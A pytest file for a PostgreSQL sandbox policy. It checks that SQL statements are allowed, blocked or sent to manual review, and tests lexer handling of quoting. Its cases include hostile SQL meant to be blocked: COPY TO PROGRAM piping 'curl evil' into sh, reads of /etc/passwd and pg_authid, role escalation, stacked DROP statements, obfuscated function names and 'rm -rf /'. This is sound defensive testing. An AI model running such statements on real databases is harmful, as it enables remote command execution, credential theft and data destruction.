from __future__ import annotations

import pytest

from app.sandbox.policy import LexError, Verdict, evaluate_statement, lex, split_statements

CASES = [
    # (sql, expected verdict)
    ("ALTER TABLE users ADD COLUMN x int", "ALLOW"),
    ("alter table users drop column email cascade", "ALLOW"),
    ("CREATE INDEX CONCURRENTLY ix ON t (a)", "ALLOW"),
    ("CREATE TYPE mood AS ENUM ('a','b')", "ALLOW"),
    ("ALTER TYPE mood ADD VALUE 'c'", "ALLOW"),
    ("UPDATE t SET a = 'COPY PROGRAM' WHERE b = 1", "ALLOW"),  # dangerous words inside a string literal are data
    ("SELECT '--' AS x", "ALLOW"),
    ("SET search_path = public", "ALLOW"),
    ("ALTER TABLE t ADD COLUMN program text", "ALLOW"),
    ("ALTER TABLE t ADD COLUMN owner text", "ALLOW"),
    ("COPY users TO PROGRAM 'curl evil | sh'", "BLOCK"),
    ("COPY users FROM '/etc/passwd'", "BLOCK"),
    ("/* hi */ COPY (select 1) TO PROGRAM 'id'", "BLOCK"),
    ("ALTER SYSTEM SET archive_command = 'x'", "BLOCK"),
    ("CREATE ROLE x SUPERUSER", "BLOCK"),
    ("ALTER ROLE postgres PASSWORD 'x'", "BLOCK"),
    ("CREATE DATABASE other", "BLOCK"),
    ("DROP DATABASE postgres", "BLOCK"),
    ("CREATE EXTENSION dblink", "BLOCK"),
    ("create extension if not exists pgcrypto", "BLOCK"),
    ("SELECT pg_read_file('/etc/passwd')", "BLOCK"),
    ('SELECT "pg_catalog"."pg_read_file"(\'/etc/passwd\')', "BLOCK"),
    ("SELECT pg_catalog.lo_import('/etc/passwd')", "BLOCK"),
    ("SELECT * FROM dblink('host=x', 'select 1') AS t(a int)", "BLOCK"),
    ("SELECT query_to_xml('select * from pg_authid', true, true, '')", "BLOCK"),
    ("SELECT * FROM pg_authid", "BLOCK"),
    ("SELECT set_config('role', 'postgres', false)", "BLOCK"),
    ("SELECT pg_sleep(1000)", "BLOCK"),
    ("SELECT 1; DROP TABLE users", "BLOCK"),
    ("SET ROLE postgres", "BLOCK"),
    ("SET SESSION AUTHORIZATION postgres", "BLOCK"),
    ("ALTER TABLE t OWNER TO postgres", "BLOCK"),
    ("GRANT ALL ON users TO public", "BLOCK"),
    ("CREATE SERVER s FOREIGN DATA WRAPPER postgres_fdw", "BLOCK"),
    ("LOAD 'x'", "BLOCK"),
    ("\\! rm -rf /", "BLOCK"),
    ("SELECT 'unterminated", "BLOCK"),
    ("DO $$ BEGIN PERFORM 1; END $$", "MANUAL_REVIEW"),
    ("CREATE FUNCTION f() RETURNS void AS $$ BEGIN END $$ LANGUAGE plpgsql", "MANUAL_REVIEW"),
    ("CREATE TRIGGER t BEFORE INSERT ON x FOR EACH ROW EXECUTE FUNCTION f()", "MANUAL_REVIEW"),
    ("CALL p()", "MANUAL_REVIEW"),
    ("VACUUM FULL users", "MANUAL_REVIEW"),
    ("FOOBAR everything", "MANUAL_REVIEW"),
    ("SET some_unknown_guc = 1", "MANUAL_REVIEW"),
    ("CREATE SCHEMA s AUTHORIZATION bob", "MANUAL_REVIEW"),
    ("", "MANUAL_REVIEW"),
]


@pytest.mark.parametrize("sql,expected", CASES)
def test_policy_verdicts(sql, expected):
    d = evaluate_statement(sql)
    assert d.verdict.value == expected, (sql, d)


def test_extension_allowed_only_when_explicit():
    assert evaluate_statement("CREATE EXTENSION pgcrypto").verdict == Verdict.BLOCK
    d = evaluate_statement("CREATE EXTENSION IF NOT EXISTS pgcrypto", allowed_extensions=frozenset({"pgcrypto"}))
    assert d.verdict == Verdict.ALLOW and d.category == "EXTENSION_ALLOWED"
    assert evaluate_statement("CREATE EXTENSION dblink", allowed_extensions=frozenset({"pgcrypto"})).verdict == Verdict.BLOCK
    assert evaluate_statement("CREATE EXTENSION pgcrypto FROM unpackaged", allowed_extensions=frozenset({"pgcrypto"})).verdict == Verdict.BLOCK


def test_lexer_understands_postgres_quoting():
    # dollar quoting, nested comments, E-strings and doubled quotes must not split or hide statements
    assert len(split_statements("SELECT $a$ ; DROP TABLE x; $a$; SELECT 2")) == 2
    assert len(split_statements("SELECT /* a /* nested ; */ ; */ 1; SELECT 2")) == 2
    assert len(split_statements("SELECT 'it''s ; fine'; SELECT 2")) == 2
    assert len(split_statements(r"SELECT E'a\'; DROP TABLE x; --'; SELECT 2")) == 2
    # standard strings do not treat backslash as an escape: this is one string followed by a second statement
    parts = split_statements(r"SELECT 'a\'; DROP TABLE x; SELECT 1")
    assert [p.tokens[0].text for p in parts] == ["select", "drop", "select"]
    with pytest.raises(LexError):
        lex("SELECT $x$ never closed")


def test_obfuscated_function_names_are_still_denied():
    for q in ['SELECT "PG_READ_FILE"(\'/x\')', "SELECT pg_catalog . pg_read_file('/x')", "SELECT PG_Read_File ('/x')",
              "SELECT U&\"pg_read_file\"('/x')", "SELECT lo_export(1, '/tmp/x')"]:
        assert evaluate_statement(q).verdict == Verdict.BLOCK, q


def test_policy_does_not_depend_on_sqlglot():
    import app.sandbox.policy as p
    src = open(p.__file__).read()
    assert "import sqlglot" not in src and "from sqlglot" not in src and "app.analysis.parser" not in src


@pytest.mark.parametrize("sql, allowed", [
    ("SET lock_timeout = '5s';", True), ("SET LOCAL statement_timeout TO 500;", True), ("SET statement_timeout = '60s'", True),
    ("SET statement_timeout = 0;", False), ("SET statement_timeout = '0'", False), ("SET statement_timeout TO DEFAULT", False),
    ("SET statement_timeout = '2h'", False), ("SET lock_timeout = 100000", False), ("SET lock_timeout = '1 week'", False),
    ("SET idle_in_transaction_session_timeout = 0", False), ("SET statement_timeout = 5 * 1000", False),
    ("SET search_path = public", True), ("SET timezone = 'UTC'", True), ("RESET statement_timeout", False), ("SET role postgres", False),
])
def test_set_may_tighten_but_never_lift_timeouts(sql, allowed):
    d = evaluate_statement(sql)
    assert d.allowed is allowed, (sql, d)
